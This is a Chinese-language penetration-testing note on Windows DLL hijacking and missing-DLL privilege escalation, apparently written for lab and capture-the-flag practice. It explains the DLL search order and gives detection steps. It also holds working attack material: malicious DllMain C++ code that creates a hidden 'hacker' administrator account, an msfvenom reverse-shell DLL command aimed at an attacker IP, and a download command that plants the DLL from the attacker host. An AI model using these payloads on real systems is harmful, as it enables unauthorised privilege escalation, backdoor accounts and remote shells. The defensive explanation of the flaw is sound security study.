# 💥 DLL 劫持與缺失 DLL 提權 (dll-hijacking)

本文件說明 Windows 環境中「動態連結函式庫 (DLL) 劫持」與「缺失 DLL (Phantom DLL)」的漏洞原理、檢測方法與利用流程。

---

## 🔍 漏洞成因與原理

當 Windows 應用程式載入 DLL 卻**未指定完整絕對路徑**時，系統會依照預設的 DLL 搜尋順序尋找對應的函式庫：
1. 應用程式自身所在目錄（`.exe` 相同資料夾）
2. 系統目錄（如 `C:\Windows\System32`）
3. 16 位元系統目錄
4. Windows 根目錄（`C:\Windows`）
5. 當前工作目錄 (CWD)
6. 系統環境變數 `PATH` 所列的目錄

### 缺失 DLL (Phantom DLL) 劫持
若高權限程式（如以 `SYSTEM` 身分執行的服務或背景軟體）啟動時嘗試載入某個在系統上**根本不存在的 DLL**，且低權限攻擊者對該程式的搜尋目錄（例如程式安裝目錄或 `PATH` 上的目錄）具備**寫入權限**，攻擊者即可將同名的惡意 DLL 放置於該目錄。當程式啟動或特定功能被觸發時，惡意 DLL 便會被高權限載入並執行。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
*   **查詢安裝目錄與檢查 ACL 寫入權限**：
    ```powershell
    # 查詢特定軟體安裝目錄
    Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | Where-Object {$_.DisplayName -like "*FileZilla*"} | Select-Object DisplayName, InstallLocation

    # 檢查目標目錄是否開放普通使用者寫入
    icacls "C:\FileZilla\FileZilla FTP Client"
    # 若輸出包含 BUILTIN\Users:(W) 或 Authenticated Users:(M)，代表具有寫入/修改權限
    ```
*   **Process Monitor (ProcMon) 分析缺失 DLL**：
    在測試機上重現服務行為，設定過濾條件（Filter）：
    - `Process Name is <target.exe>` -> Include
    - `Operation is CreateFile` -> Include
    - `Path contains .dll` -> Include
    - `Result is not SUCCESS` -> Include
    *若觀察到 `NAME NOT FOUND` 或在非系統路徑嘗試載入，即為潛在劫持點。*

*   **使用 strings 檢查二進位檔內引用的 DLL**：
    ```cmd
    strings "C:\Services\EnterpriseService.exe" | findstr /i ".dll"
    ```

### 2. 基本利用方法

1.  **編寫惡意 DLL 原始碼 (C++)**：
    在 `DllMain` 的 `DLL_PROCESS_ATTACH` 事件中置入提權程式碼：
    ```cpp
    #include <stdlib.h>
    #include <windows.h>

    BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
        switch (ul_reason_for_call) {
            case DLL_PROCESS_ATTACH:
                // 新增高權限管理員帳戶
                system("net user hacker Password123! /add");
                system("net localgroup administrators hacker /add");
                break;
            case DLL_THREAD_ATTACH:
            case DLL_THREAD_DETACH:
            case DLL_PROCESS_DETACH:
                break;
        }
        return TRUE;
    }
    ```

2.  **交叉編譯惡意 DLL**：
    ```bash
    x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o TextShaping.dll
    # 或直接使用 msfvenom 生成 reverse shell dll
    msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=<PORT> -f dll -o TextShaping.dll
    ```

3.  **上傳並部署 DLL**：
    ```powershell
    iwr -uri "http://<KALI_IP>:<PORT>/TextShaping.dll" -OutFile "C:\FileZilla\FileZilla FTP Client\TextShaping.dll"
    ```

4.  **觸發執行**：
    重啟目標應用程式或服務，惡意代碼即以該程序權限執行。

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[../Windows手法/Windows 提權]]（分析目標系統上以系統權限執行的 `FileZilla` 客戶端與 `EnterpriseService.exe`，發現其嘗試載入缺失之 DLL 檔案，且一般使用者對該程式目錄擁有寫入權限；編譯同名惡意 DLL 置入目錄後重新觸發，成功新增本機管理員帳號提權至 SYSTEM）。
